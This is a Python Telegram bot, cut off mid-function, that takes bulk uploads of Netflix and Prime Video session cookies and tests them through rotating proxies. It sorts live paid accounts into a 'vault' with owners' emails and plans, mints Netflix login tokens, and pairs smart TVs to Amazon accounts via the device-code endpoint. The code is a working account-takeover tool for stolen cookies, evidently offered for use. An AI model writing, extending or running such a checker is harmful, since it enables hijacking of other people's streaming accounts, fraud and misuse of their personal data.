#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Netflix + Prime Video cookie checker bot.
Telegram front-end + account vault + ZIP export.
"""

import os
import re
import sys
import json
import html
import time
import shutil
import hashlib
import secrets
import zipfile
import subprocess
import threading
import traceback
from datetime import datetime

import requests
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from dotenv import load_dotenv
    load_dotenv()
except Exception:
    pass

# ======================================================================
# ENVIRONMENT
# ======================================================================
BOT_TOKEN = (os.environ.get("BOT_TOKEN") or "").strip()
if not BOT_TOKEN:
    print("[FATAL] BOT_TOKEN missing")
    sys.exit(1)

ADMIN_CHAT_IDS = {
    c.strip()
    for c in (os.environ.get("ADMIN_CHAT_IDS") or os.environ.get("ALLOWED_CHAT_IDS") or "")
    .replace(";", ",")
    .split(",")
    if c.strip()
}

DATA_DIR = (os.environ.get("DATA_DIR") or "/var/data").strip() or "/var/data"
os.makedirs(DATA_DIR, exist_ok=True)
os.chdir(DATA_DIR)

INBOX_DIR = "inbox"
JOBS_DIR = "jobs"
ACC_DIR = "accounts"
PROXY_FILE = "proxy.txt"
for _d in (INBOX_DIR, JOBS_DIR, ACC_DIR):
    os.makedirs(_d, exist_ok=True)

MAX_UPLOAD_MB = int(os.environ.get("MAX_UPLOAD_MB", "50") or 50)
MAX_UPLOAD_BYTES = MAX_UPLOAD_MB * 1024 * 1024
THREADS = int(os.environ.get("THREADS", "80") or 80)
MAX_THREADS = int(os.environ.get("MAX_THREADS", "200") or 200)
ANIM_INTERVAL = float(os.environ.get("ANIM_INTERVAL", "0.9") or 0.9)
SEEN_TTL_DAYS = int(os.environ.get("SEEN_TTL_DAYS", "3") or 3)
CONNECT_TIMEOUT = float(os.environ.get("CONNECT_TIMEOUT", "8") or 8)
READ_TIMEOUT = float(os.environ.get("READ_TIMEOUT", "14") or 14)
TIMEOUT = (CONNECT_TIMEOUT, READ_TIMEOUT)

ALLOWED_EXTS = {".txt", ".zip", ".rar"}
SEEN_FILES = {"nf": "seen_nf.txt", "pv": "seen_pv.txt"}
SERVICE_LABEL = {"nf": "Netflix", "pv": "Prime Video"}
SERVICE_ICON = {"nf": "🔴", "pv": "🔵"}

PLAN_ORDER = ["premium", "standard", "standard_with_ads", "basic", "mobile"]
PLAN_LABEL = {
    "premium": "Premium",
    "standard": "Standard",
    "standard_with_ads": "Standard with Ads",
    "basic": "Basic",
    "mobile": "Mobile",
    "prime": "Prime",
    "prime_video": "Prime Video",
}

NF_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
         "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36")
NF_ACCOUNT_URL = "https://www.netflix.com/YourAccount"
NF_NFTOKEN_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"

PV_BROWSER_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                 "(KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36")
AMZ_CBL_URL = "https://www.amazon.com/a/code"
AMZ_ACCOUNT_URL = "https://www.amazon.com/gp/video/settings"
PV_HDRS = {
    "User-Agent": PV_BROWSER_UA,
    "Accept-Language": "en-US,en;q=0.9",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
}

TELEGRAM_API = "https://api.telegram.org/bot" + BOT_TOKEN

_print_lock = threading.Lock()


def log(msg):
    with _print_lock:
        print("[%s] %s" % (datetime.now().strftime("%H:%M:%S"), msg), flush=True)


# ======================================================================
# PROXIES
# ======================================================================
_proxy_lock = threading.Lock()
_proxy_idx = 0
PROXIES = []


def parse_proxy_line(line):
    line = (line or "").strip()
    if not line or line.startswith("#"):
        return None
    if "://" in line:
        return line
    parts = line.split(":")
    try:
        if len(parts) == 2:
            return "http://%s:%s" % (parts[0], parts[1])
        if len(parts) == 4:
            return "http://%s:%s@%s:%s" % (parts[2], parts[3], parts[0], parts[1])
    except Exception:
        return None
    return None


def load_proxies():
    global PROXIES
    found = []
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                p = parse_proxy_line(line)
                if p:
                    found.append(p)
    PROXIES = found
    log("proxies loaded: %d" % len(PROXIES))
    return PROXIES


def next_proxy():
    global _proxy_idx
    if not PROXIES:
        return None
    with _proxy_lock:
        p = PROXIES[_proxy_idx % len(PROXIES)]
        _proxy_idx += 1
        return p


def proxy_dict(p):
    if not p:
        return None
    return {"http": p, "https": p}


# ======================================================================
# HTTP SESSION (thread local, reused)
# ======================================================================
_tls = threading.local()


def http():
    s = getattr(_tls, "session", None)
    if s is None:
        s = requests.Session()
        s.trust_env = False
        _tls.session = s
    return s


# ======================================================================
# HELPERS
# ======================================================================
def cookie_header(raw):
    raw = (raw or "").strip()
    if raw.lower().startswith("cookie:"):
        raw = raw.split(":", 1)[1].strip()
    return raw


def fingerprint(svc, raw):
    if svc == "nf":
        m = re.search(r"NetflixId=([^;\s\"']+)", raw)
        key = m.group(1) if m else raw.strip()
    else:
        m = (re.search(r"at-main=([^;\s\"']+)", raw)
             or re.search(r"session-token=([^;\s\"']+)", raw))
        key = m.group(1) if m else raw.strip()
    return hashlib.sha1(key.encode("utf-8", "ignore")).hexdigest()


def mask(value, keep=3):
    value = (value or "").strip()
    if not value:
        return "-"
    if "@" in value:
        user, _, dom = value.partition("@")
        return (user[:keep] + "***@" + dom) if user else value
    return value[:keep] + "***" + value[-2:] if len(value) > keep + 2 else value


def esc(value):
    return html.escape(str(value if value is not None else "-"), quote=False)


def new_job_id():
    return datetime.now().strftime("%Y%m%d_%H%M%S") + "_" + secrets.token_hex(3)


# ======================================================================
# DEDUPE STORE (expiring)
# ======================================================================
def seen_path(svc):
    return SEEN_FILES[svc]


def load_seen(svc):
    path = seen_path(svc)
    out = {}
    if not os.path.exists(path):
        return out
    cutoff = time.time() - SEEN_TTL_DAYS * 86400
    changed = False
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as fh:
            for line in fh:
                line = line.strip()
                if not line:
                    continue
                if "\t" in line:
                    ts_s, fp = line.split("\t", 1)
                    try:
                        ts = float(ts_s)
                    except ValueError:
                        continue
                else:
                    ts, fp = time.time(), line
                    changed = True
                if ts >= cutoff:
                    out[fp] = ts
                else:
                    changed = True
    except Exception as exc:
        log("load_seen failed: %s" % exc)
    if changed:
        rewrite_seen(svc, out)
    return out


def rewrite_seen(svc, mapping):
    path = seen_path(svc)
    tmp = path + ".tmp"
    try:
        with open(tmp, "w", encoding="utf-8") as fh:
            for fp, ts in mapping.items():
                fh.write("%.0f\t%s\n" % (ts, fp))
        os.replace(tmp, path)
    except Exception as exc:
        log("rewrite_seen failed: %s" % exc)


def add_seen(svc, fps):
    if not fps:
        return
    mapping = load_seen(svc)
    now = time.time()
    for fp in fps:
        mapping[fp] = now
    rewrite_seen(svc, mapping)


def reset_seen(svc=None):
    removed = 0
    targets = [svc] if svc else list(SEEN_FILES.keys())
    for s in targets:
        path = seen_path(s)
        if os.path.exists(path):
            try:
                os.remove(path)
                removed += 1
            except Exception:
                pass
    return removed


# ======================================================================
# ACCOUNT VAULT
# ======================================================================
def vault_path(chat_id, svc):
    return os.path.join(ACC_DIR, "%s_%s.json" % (chat_id, svc))


def load_vault(chat_id, svc):
    path = vault_path(chat_id, svc)
    if not os.path.exists(path):
        return []
    try:
        with open(path, "r", encoding="utf-8") as fh:
            data = json.load(fh)
        return data if isinstance(data, list) else []
    except Exception:
        return []


def save_vault(chat_id, svc, items):
    path = vault_path(chat_id, svc)
    tmp = path + ".tmp"
    with open(tmp, "w", encoding="utf-8") as fh:
        json.dump(items, fh, indent=2, ensure_ascii=False)
    os.replace(tmp, path)


def vault_fingerprints(chat_id, svc):
    return {it.get("fp") for it in load_vault(chat_id, svc) if it.get("fp")}


def store_account(chat_id, svc, record):
    items = load_vault(chat_id, svc)
    items.append(record)
    save_vault(chat_id, svc, items)
    return len(items) - 1


# ======================================================================
# COOKIE PARSING
# ======================================================================
NF_KEYS = ("NetflixId", "SecureNetflixId")
PV_KEYS = ("at-main", "session-token", "x-main", "at-main-av", "ubid-main")


def looks_like_cookie_line(line):
    line = (line or "").strip()
    if len(line) < 20:
        return False
    if "=" not in line:
        return False
    if line.startswith("//") or line.startswith("#"):
        return False
    if line.startswith("{"):
        return False
    if ":" in line and ";" not in line and "=" not in line.split(":")[-1]:
        return False
    return True


def has_auth_key(raw, svc):
    keys = NF_KEYS if svc == "nf" else PV_KEYS
    return any(k + "=" in raw for k in keys)


def split_cookies(text, svc):
    """Splits a cookie dump into individual cookies, line-aware."""
    text = (text or "").replace("\r\n", "\n").replace("\r", "\n")
    blocks = re.split(r"\n\s*\n|\n\s*={3,}\s*\n|\n\s*-{4,}\s*\n", text)
    out = []

    for block in blocks:
        block = block.strip()
        if not block:
            continue
        lines = [l.strip() for l in block.split("\n") if l.strip()]
        if not lines:
            continue
        if len(lines) == 1:
            if looks_like_cookie_line(lines[0]):
                out.append(lines[0])
            continue
        line_like = sum(1 for l in lines if looks_like_cookie_line(l))
        if line_like >= max(1, int(len(lines) * 0.7)):
            for l in lines:
                if looks_like_cookie_line(l):
                    out.append(l)
        else:
            out.append(block)

    if not out:
        for line in text.split("\n"):
            if looks_like_cookie_line(line):
                out.append(line.strip())

    keyed = [c for c in out if has_auth_key(c, svc)]
    return keyed if keyed else out


# ======================================================================
# NETFLIX CHECKER CORE
# ======================================================================
RE_NF_EMAIL = re.compile(r'"email"\s*:\s*"([^"]+)"')
RE_NF_COUNTRY = re.compile(r'"countryOfSignup"\s*:\s*"([A-Za-z]{2})"')
RE_NF_PLAN = re.compile(r'"localizedPlanName"\s*:\s*"([^"]+)"')
RE_NF_PLAN2 = re.compile(r'"planName"\s*:\s*"([^"]+)"')
RE_NF_PLAN3 = re.compile(r'"plan"\s*:\s*"([^"]+)"')
RE_NF_STATUS = re.compile(r'"membershipStatus"\s*:\s*"([A-Z_]+)"')
RE_NF_NEXT = re.compile(r'"nextBillingDate"\s*:\s*"([^"]+)"')
RE_NF_FIRST = re.compile(r'"firstName"\s*:\s*"([^"]+)"')
RE_NF_NFID = re.compile(r'"netflixId"\s*:\s*"?(\d+)')
RE_NF_PHONE = re.compile(r'"phoneNumber"\s*:\s*"([^"]+)"')


def nf_plan_key(label):
    low = (label or "").strip().lower()
    if not low:
        return None
    if "premium" in low:
        return "premium"
    if "standard" in low and ("ads" in low or "with ad" in low):
        return "standard_with_ads"
    if "standard" in low:
        return "standard"
    if "basic" in low:
        return "basic"
    if "mobile" in low:
        return "mobile"
    return None


def extract_nf_info(page):
    page = page or ""
    info = {}
    for key, rx in (
        ("email", RE_NF_EMAIL),
        ("country", RE_NF_COUNTRY),
        ("plan", RE_NF_PLAN),
        ("status", RE_NF_STATUS),
        ("next_billing", RE_NF_NEXT),
        ("first_name", RE_NF_FIRST),
        ("netflix_id", RE_NF_NFID),
        ("phone", RE_NF_PHONE),
    ):
        m = rx.search(page)
        if m:
            info[key] = m.group(1).strip()
    if "plan" not in info:
        for rx in (RE_NF_PLAN2, RE_NF_PLAN3):
            m = rx.search(page)
            if m:
                info["plan"] = m.group(1).strip()
                break
    if '"isMember":true' in page or '"isMember": true' in page:
        info["is_member"] = True
    return info


def nf_fetch_account(raw, proxy):
    headers = {
        "User-Agent": NF_UA,
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Cookie": cookie_header(raw),
        "Upgrade-Insecure-Requests": "1",
    }
    return http().get(
        NF_ACCOUNT_URL,
        headers=headers,
        proxies=proxy_dict(proxy),
        allow_redirects=True,
        timeout=TIMEOUT,
        verify=False,
    )


def nf_create_nftoken(raw, proxy):
    try:
        headers = {
            "User-Agent": NF_UA,
            "Accept": "application/json",
            "Content-Type": "application/json",
            "Cookie": cookie_header(raw),
        }
        resp = http().post(
            NF_NFTOKEN_URL,
            headers=headers,
            data="{}",
            proxies=proxy_dict(proxy),
            timeout=TIMEOUT,
            verify=False,
        )
        if resp.status_code == 200:
            try:
                data = resp.json()
            except Exception:
                return None
            token = data.get("token") or data.get("nftoken") or data.get("esn")
            if isinstance(token, dict):
                token = token.get("token")
            if token:
                return {"token": token, "raw": data}
    except Exception:
        pass
    return None


def check_netflix_cookie(raw, proxy):
    last_err = None
    for attempt in range(2):
        use_proxy = proxy if attempt == 0 else next_proxy()
        try:
            resp = nf_fetch_account(raw, use_proxy)
        except Exception as exc:
            last_err = str(exc)[:110]
            continue

        body = resp.text or ""
        low = body.lower()
        url_low = (resp.url or "").lower()

        if "signin" in url_low or 'id="signin"' in low or "login-form" in low:
            return {"status": "bad", "reason": "logged out", "info": {}}

        info = extract_nf_info(body)
        status_word = (info.get("status") or "").upper()

        if resp.status_code == 200 and (info.get("plan") or status_word or info.get("is_member")):
            if status_word in ("ON_HOLD", "HOLD"):
                return {"status": "free", "reason": "on hold", "info": info}
            if status_word and status_word not in ("CURRENT_MEMBER", "MEMBER", "ACTIVE"):
                return {"status": "bad", "reason": status_word.lower(), "info": info}
            key = nf_plan_key(info.get("plan"))
            if not key:
                return {"status": "free", "reason": "free plan", "info": info}
            info["plan_key"] = key
            return {"status": "hit", "info": info,
                    "nftoken": nf_create_nftoken(raw, use_proxy)}

        if "not a member" in low or "restart your membership" in low:
            return {"status": "free", "reason": "not a member", "info": info}
        if resp.status_code in (301, 302, 303):
            return {"status": "bad", "reason": "redirect", "info": info}
        return {"status": "bad", "reason": "no plan data (http %d)" % resp.status_code, "info": info}

    return {"status": "error", "reason": last_err or "request failed", "info": {}}


# ======================================================================
# PRIME VIDEO CHECKER CORE
# ======================================================================
def build_amazon_cookie_header(cookies):
    return "; ".join("%s=%s" % (k, v) for k, v in cookies.items())


def pv_cookie_dict(raw):
    out = {}
    for part in cookie_header(raw).split(";"):
        part = part.strip()
        if not part or "=" not in part:
            continue
        k, _, v = part.partition("=")
        out[k.strip()] = v.strip()
    return out


def validate_session(cookies, proxy):
    if not any(k in cookies for k in ("at-main", "at-main-av", "session-token")):
        return {"valid": False, "error": "missing auth cookies"}
    try:
        resp = http().get(
            AMZ_CBL_URL,
            headers={**PV_HDRS, "Cookie": build_amazon_cookie_header(cookies)},
            proxies=proxy_dict(proxy),
            allow_redirects=False,
            timeout=TIMEOUT,
            verify=False,
        )
    except Exception as exc:
        return {"valid": False, "error": str(exc)[:110]}
    if resp.status_code in (301, 302) and "signin" in (resp.headers.get("Location") or ""):
        return {"valid": False, "error": "logged out"}
    if resp.status_code == 200:
        return {"valid": True}
    return {"valid": False, "error": "http %d" % resp.status_code}


def fetch_subscription_details(cookies, proxy):
    lc = cookies.get("lc-main-av") or cookies.get("lc-main") or "en_US"
    info = {
        "valid": True,
        "country": lc.split("_")[-1].upper() if "_" in lc else "US",
        "account_name": None,
        "is_subscribed": False,
        "plan": "Prime Video",
    }
    try:
        resp = http().get(
            AMZ_ACCOUNT_URL,
            headers={**PV_HDRS, "Cookie": build_amazon_cookie_header(cookies)},
            proxies=proxy_dict(proxy),
            allow_redirects=True,
            timeout=TIMEOUT,
            verify=False,
        )
        body = resp.text or ""
    except Exception as exc:
        info["error"] = str(exc)[:110]
        return info

    low = body.lower()
    if '"isprime":true' in low or '"isprime": true' in low or "prime membership" in low:
        info["is_subscribed"] = True
    if "prime video" in low and "prime-video" in low:
        info["is_subscribed"] = True
    m = re.search(r'"name"\s*:\s*"([^"]{2,60})"', body)
    if m:
        info["account_name"] = m.group(1).strip()
    m = re.search(r'"customerId"\s*:\s*"([^"]+)"', body)
    if m:
        info["customer_id"] = m.group(1)
    if "prime" in low:
        info["plan"] = "Prime"
    return info


def check_prime_cookie(raw, proxy):
    cookies = pv_cookie_dict(raw)
    last_err = None
    for attempt in range(2):
        use_proxy = proxy if attempt == 0 else next_proxy()
        val = validate_session(cookies, use_proxy)
        if not val.get("valid"):
            err = (val.get("error") or "")
            if "logged out" in err or "missing" in err:
                return {"status": "bad", "reason": err, "info": {}}
            last_err = err
            continue

        det = fetch_subscription_details(cookies, use_proxy)
        if det.get("error") and not det.get("is_subscribed"):
            last_err = det["error"]
            continue
        if not det.get("is_subscribed"):
            return {"status": "free", "reason": "no prime subscription", "info": det}
        det["plan_key"] = "prime"
        return {"status": "hit", "info": det}

    return {"status": "error", "reason": last_err or "request failed", "info": {}}


def pair_smart_tv(raw, tv_code, proxy):
    code = re.sub(r"[^A-Za-z0-9]", "", tv_code or "").upper()
    if len(code) != 6:
        return {"success": False, "error": "TV code must be 6 characters"}
    cookies = pv_cookie_dict(raw)
    headers = {**PV_HDRS, "Cookie": build_amazon_cookie_header(cookies)}
    try:
        resp = http().get(AMZ_CBL_URL, headers=headers, proxies=proxy_dict(proxy),
                          allow_redirects=False, timeout=TIMEOUT, verify=False)
    except Exception as exc:
        return {"success": False, "error": "CBL unreachable: %s" % exc}
    if resp.status_code in (301, 302) and "signin" in (resp.headers.get("Location") or ""):
        return {"success": False, "error": "cookie logged out"}
    body = resp.text or ""
    m = (re.search(r'name="csrf"\s+value="([^"]+)"', body)
         or re.search(r'"csrf"\s*:\s*"([^"]+)"', body)
         or re.search(r'csrfToken["\']?\s*[:=]\s*["\']([^"\']+)', body))
    csrf = m.group(1) if m else ""
    try:
        resp2 = http().post(
            AMZ_CBL_URL,
            headers={**headers, "Content-Type": "application/x-www-form-urlencoded",
                     "anti-csrftoken-a2z": csrf},
            data={"code": code, "csrf": csrf, "appAction": "REGISTER_DEVICE"},
            proxies=proxy_dict(proxy),
            allow_redirects=True,
            timeout=TIMEOUT,
            verify=False,
        )
    except Exception as exc:
        return {"success": False, "error": "pair failed: %s" % exc}
    low = (resp2.text or "").lower()
    if resp2.status_code == 200 and ("success" in low or "registered" in low or "all set" in low):
        return {"success": True}
    if "invalid" in low or "expired" in low:
        return {"success": False, "error": "invalid or expired code"}
    return {"success": False, "error": "no confirmation (http %d)" % resp2.status_code}


CHECKERS = {"nf": check_netflix_cookie, "pv": check_prime_cookie}


# ======================================================================
# TELEGRAM API
# ======================================================================
def api(method, files=None, **params):
    url = "%s/%s" % (TELEGRAM_API, method)
    for _ in range(3):
        try:
            if files:
                resp = requests.post(url, data=params, files=files, timeout=120)
            else:
                resp = requests.post(url, json=params, timeout=60)
            data = resp.json()
            if data.get("ok"):
                return data.get("result")
            if data.get("error_code") == 429:
                time.sleep(int((data.get("parameters") or {}).get("retry_after", 2)))
                continue
            return None
        except Exception:
            time.sleep(1.5)
    return None


def send_message(chat_id, text, keyboard=None, preview=False):
    params = {"chat_id": chat_id, "text": text, "parse_mode": "HTML",
              "disable_web_page_preview": not preview}
    if keyboard:
        params["reply_markup"] = {"inline_keyboard": keyboard}
    return api("sendMessage", **params)


def edit_message(chat_id, message_id, text, keyboard=None):
    params = {"chat_id": chat_id, "message_id": message_id, "text": text,
              "parse_mode": "HTML", "disable_web_page_preview": True}
    if keyboard:
        params["reply_markup"] = {"inline_keyboard": keyboard}
    return api("editMessageText", **params)


def answer_cb(cb_id, text=""):
    return api("answerCallbackQuery", callback_query_id=cb_id, text=text[:190])


def send_document(chat_id, path, caption=""):
    try:
        with open(path, "rb") as fh:
            return api("sendDocument",
                       files={"document": (os.path.basename(path), fh, "application/zip")},
                       chat_id=chat_id, caption=caption[:900], parse_mode="HTML")
    except Exception as exc:
        log("send_document failed: %s" % exc)
        return None


def get_file_path(file_id):
    res = api("getFile", file_id=file_id)
    return (res or {}).get("file_path")


def download_file(file_path, dest):
    url = "https://api.telegram.org/file/bot%s/%s" % (BOT_TOKEN, file_path)
    with requests.get(url, stream=True, timeout=300) as resp:
        resp.raise_for_status()
        with open(dest, "wb") as fh:
            for chunk in resp.iter_content(65536):
                fh.write(chunk)
    return dest


# ======================================================================
# LIVE ANIMATION
# ======================================================================
SPIN = ["◐", "◓", "◑", "◒"]
PULSE = ["▁", "▂", "▃", "▄", "▅", "▆", "▇", "█", "▇", "▆", "▅", "▄", "▃", "▂"]


class LiveStatus:
    def __init__(self, chat_id, svc, total):
        self.chat_id = chat_id
        self.svc = svc
        self.total = total
        self.done = 0
        self.hits = 0
        self.free = 0
        self.bad = 0
        self.errors = 0
        self.dupes = 0
        self.started = time.time()
        self.message_id = None
        self.lock = threading.Lock()
        self.stop = threading.Event()
        self.thread = None

    def start(self):
        self.thread = threading.Thread(target=self._loop, daemon=True)
        self.thread.start()

    def bump(self, key):
        with self.lock:
            setattr(self, key, getattr(self, key) + 1)
            if key != "dupes":
                self.done += 1

    def render(self, finished=False):
        with self.lock:
            elapsed = max(time.time() - self.started, 0.001)
            cpm = int(self.done / elapsed * 60)
            pct = 100 if self.total == 0 else int(self.done / self.total * 100)
            bar_len = 14
            filled = int(bar_len * pct / 100)
            bar = "█" * filled + "░" * (bar_len - filled)
            spin = SPIN[int(elapsed * 4) % len(SPIN)] if not finished else "✔"
            pulse = PULSE[int(elapsed * 6) % len(PULSE)] if not finished else "█"
            head = "🏁 <b>Finished</b>" if finished else "%s <b>Checking…</b>" % spin
            return (
                "%s\n%s <b>%s</b>\n"
                "<code>%s</code> %d%%\n\n"
                "✅ Hits <b>%d</b>   ⬜ Free <b>%d</b>\n"
                "⛔ Dead <b>%d</b>   ⚠️ Errors <b>%d</b>\n\n"
                "⚡ %s %d CPM\n"
                "📦 %d / %d"
            ) % (head, SERVICE_ICON[self.svc], SERVICE_LABEL[self.svc],
                 bar, pct, self.hits, self.free, self.bad, self.errors,
                 pulse, cpm, self.done, self.total)

    def _loop(self):
        res = send_message(self.chat_id, self.render())
        if res:
            self.message_id = res.get("message_id")
        while not self.stop.wait(ANIM_INTERVAL):
            if self.message_id:
                edit_message(self.chat_id, self.message_id, self.render())

    def finish(self):
        self.stop.set()
        if self.thread:
            self.thread.join(timeout=3)
        if self.message_id:
            edit_message(self.chat_id, self.message_id, self.render(finished=True))


# ======================================================================
# UNPACKING
# ======================================================================
def run_tool(cmd, cwd):
    try:
        return subprocess.run(cmd, cwd=cwd, capture_output=True, timeout=300).returncode == 0
    except Exception:
        return False


def extract_rar(path, dest):
    os.makedirs(dest, exist_ok=True)
    base = os.path.dirname(path)
    if run_tool(["bsdtar", "-xf", path, "-C", dest], base):
        return True
    if run_tool(["7z", "x", "-y", "-o" + dest, path], base):
        return True
    if run_tool(["7za", "x", "-y", "-o" + dest, path], base):
        return True
    if run_tool(["unrar", "x", "-o+", "-y", path, dest + "/"], base):
        return True
    if run_tool(["unrar-free", "-x", path, dest + "/"], base):
        return True
    try:
        import rarfile
        with rarfile.RarFile(path) as rf:
            rf.extractall(dest)
        return True
    except Exception:
        return False


def unpack_archive(src, dest):
    os.makedirs(dest, exist_ok=True)
    ext = os.path.splitext(src)[1].lower()

    if ext == ".zip":
        try:
            with zipfile.ZipFile(src) as zf:
                bad = zf.testzip()
                if bad:
                    raise zipfile.BadZipFile(bad)
                zf.extractall(dest)
        except Exception as exc:
            log("zip extract failed: %s" % exc)
            if not extract_rar(src, dest):
                raise ValueError("invalid zip (corrupt or not a zip)")
    elif ext == ".rar":
        if not extract_rar(src, dest):
            raise ValueError("invalid rar (no working extractor)")
    else:
        return [src]

    found = []
    for root, _dirs, names in os.walk(dest):
        for name in names:
            if name.lower().endswith((".txt", ".json")):
                found.append(os.path.join(root, name))
    return found


# ======================================================================
# JOB RUNNER
# ======================================================================
def run_job(chat_id, svc, cookies, job_dir):
    try:
        out_dir = os.path.join(job_dir, "out")
        os.makedirs(out_dir, exist_ok=True)
        status = LiveStatus(chat_id, svc, len(cookies))
        status.start()

        checker = CHECKERS[svc]
        lock = threading.Lock()
        queue = list(cookies)
        queue.reverse()
        reasons = []

        def worker():
            while True:
                with lock:
                    if not queue:
                        return
                    _idx, raw = queue.pop()
                try:
                    result = checker(raw, next_proxy())
                except Exception as exc:
                    result = {"status": "error", "reason": str(exc)[:110], "info": {}}

                state = result.get("status")
                info = result.get("info") or {}

                if state == "hit":
                    plan_key = info.get("plan_key") or ("prime" if svc == "pv" else "unknown")
                    record = {
                        "fp": fingerprint(svc, raw),
                        "plan": plan_key,
                        "plan_label": PLAN_LABEL.get(plan_key, plan_key),
                        "email": info.get("email") or info.get("account_name") or "",
                        "country": (info.get("country") or "XX").upper(),
                        "cookie": raw,
                        "nftoken": (result.get("nftoken") or {}).get("token") or "",
                        "added": datetime.now().strftime("%Y-%m-%d %H:%M"),
                    }
                    with lock:
                        store_account(chat_id, svc, record)
                        fname = "%s_%s_%s.txt" % (plan_key, record["country"],
                                                  record["fp"][:8])
                        with open(os.path.join(out_dir, fname), "w", encoding="utf-8") as fh:
                            fh.write(raw.strip() + "\n")
                    status.bump("hits")
                elif state == "free":
                    status.bump("free")
                elif state == "error":
                    status.bump("errors")
                    if len(reasons) < 5:
                        reasons.append(result.get("reason", "error"))
                else:
                    status.bump("bad")
                    if len(reasons) < 5:
                        reasons.append(result.get("reason", "dead"))

        pool = min(THREADS, MAX_THREADS, max(len(cookies), 1))
        threads = [threading.Thread(target=worker, daemon=True) for _ in range(pool)]
        for t in threads:
            t.start()
        for t in threads:
            t.join()

        status.finish()

        if status.hits == 0:
            text = "😕 <b>No membership accounts found.</b>\n"
            text += "Checked %d cookie(s) — dead %d, free %d, errors %d." % (
                status.done, status.bad, status.free, status.errors)
            if reasons:
                text += "\n\n<b>Sample reasons</b>\n" + "\n".join(
                    "• " + esc(r) for r in reasons)
            if not PROXIES:
                text += "\n\n⚠️ No proxies loaded — add <code>proxy.txt</code>."
            send_message(chat_id, text)
            return

        zip_path = os.path.join(
            job_dir, "%s_hits_%s.zip" % (SERVICE_LABEL[svc].replace(" ", ""),
                                         os.path.basename(job_dir)))
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
            for name in sorted(os.listdir(out_dir)):
                zf.write(os.path.join(out_dir, name), name)

        caption = ("📦 <b>%s</b>\n✅ %d hit(s)\n⬜ %d free\n⛔ %d dead\n⚠️ %d error"
                   % (SERVICE_LABEL[svc], status.hits, status.free, status.bad, status.errors))
        send_document(chat_id, zip_path, caption)
        send_message(chat_id, "Open the vault to log in:",
                     [[{"text": "📂 Browse accounts", "callback_data": "v|%s|all|0" % svc}]])
    except Exception:
        log("run_job crashed:\n" + traceback.format_exc())
        send_message(chat_id, "❌ Job crashed:\n<code>%s</code>"
                     % esc(traceback.format_exc()[-400:]))


def handle_document(chat_id, doc):
    name = doc.get("file_name") or "upload.txt"
    ext = os.path.splitext(name)[1].lower()
    if ext not in ALLOWED_EXTS:
        send_message(chat_id, "❌ Only <b>.txt</b>, <b>.zip</b> or <b>.rar</b> are accepted.")
        return

    size = doc.get("file_size") or 0
    if size > MAX_UPLOAD_BYTES:
        send_message(chat_id, "❌ Too large. Limit is %d MB." % MAX_UPLOAD_MB)
        return

    svc = PENDING.get(chat_id, {}).get("svc")
    if not svc:
        send_message(chat_id, "Pick a service first:", [[
            {"text": "🔴 Netflix", "callback_data": "s|nf"},
            {"text": "🔵 Prime Video", "callback_data": "s|pv"},
        ]])
        return

    job_dir = os.path.join(JOBS_DIR, new_job_id())
    in_dir = os.path.join(job_dir, "in")
    os.makedirs(in_dir, exist_ok=True)

    fpath = get_file_path(doc.get("file_id"))
    if not fpath:
        send_message(chat_id, "❌ Could not fetch the file from Telegram.")
        return
    local = os.path.join(in_dir, name)
    try:
        download_file(fpath, local)
    except Exception as exc:
        send_message(chat_id, "❌ Download failed: %s" % esc(exc))
        return

    try:
        files = unpack_archive(local, os.path.join(in_dir, "x"))
    except ValueError as exc:
        send_message(chat_id, "❌ %s" % esc(str(exc)))
        return

    raw_cookies = []
    for file_path in files:
        try:
            with open(file_path, "r", encoding="utf-8", errors="ignore") as fh:
                raw_cookies.extend(split_cookies(fh.read(), svc))
        except Exception:
            continue

    # de-duplicate identical cookies inside the batch
    deduped, seen_batch = [], set()
    for raw in raw_cookies:
        fp = fingerprint(svc, raw)
        if fp in seen_batch:
            continue
        seen_batch.add(fp)
        deduped.append(raw)

    if not deduped:
        send_message(chat_id, "❌ No cookies recognised inside that file.\n"
                              "Expected one cookie per line (NetflixId=… / at-main=…).")
        return

    vault_fps = vault_fingerprints(chat_id, svc)
    seen = load_seen(svc)
    fresh, dupes = [], 0
    for raw in deduped:
        fp = fingerprint(svc, raw)
        if fp in vault_fps or fp in seen:
            dupes += 1
            continue
        vault_fps.add(fp)
        fresh.append((len(fresh), raw))

    if not fresh:
        send_message(
            chat_id,
            "ℹ️ All <b>%d</b> cookies are already known.\n\n"
            "Use /resetseen to wipe the history." % dupes)
        return

    add_seen(svc, [fingerprint(svc, r) for _, r in fresh])
    send_message(chat_id, "%s <b>%s</b>\n📥 %d queued\n♻️ %d skipped"
                 % (SERVICE_ICON[svc], SERVICE_LABEL[svc], len(fresh), dupes))
    threading.Thread(target=run_job, args=(chat_id, svc, fresh, job_dir),
                     daemon=True).start()


# ======================================================================
# UI
# ======================================================================
PENDING = {}


def is_admin(chat_id):
    if not ADMIN_CHAT_IDS:
        return True
    return str(chat_id) in ADMIN_CHAT_IDS


def main_menu(chat_id):
    rows = [
        [{"text": "🔴 Netflix", "callback_data": "s|nf"},
         {"text": "🔵 Prime Video", "callback_data": "s|pv"}],
        [{"text": "📂 Netflix accounts", "callback_data": "v|nf|all|0"},
         {"text": "📂 Prime accounts", "callback_data": "v|pv|all|0"}],
    ]
    if is_admin(chat_id):
        rows.append([{"text": "♻️ Reset seen DB", "callback_data": "r|all"}])
    return rows


def vault_rows(chat_id, svc, plan, page):
    items = load_vault(chat_id, svc)
    plans = [p for p in PLAN_ORDER + ["prime"] if any(i.get("plan") == p for i in items)]
    rows = []
    if plans:
        row = []
        for p in plans:
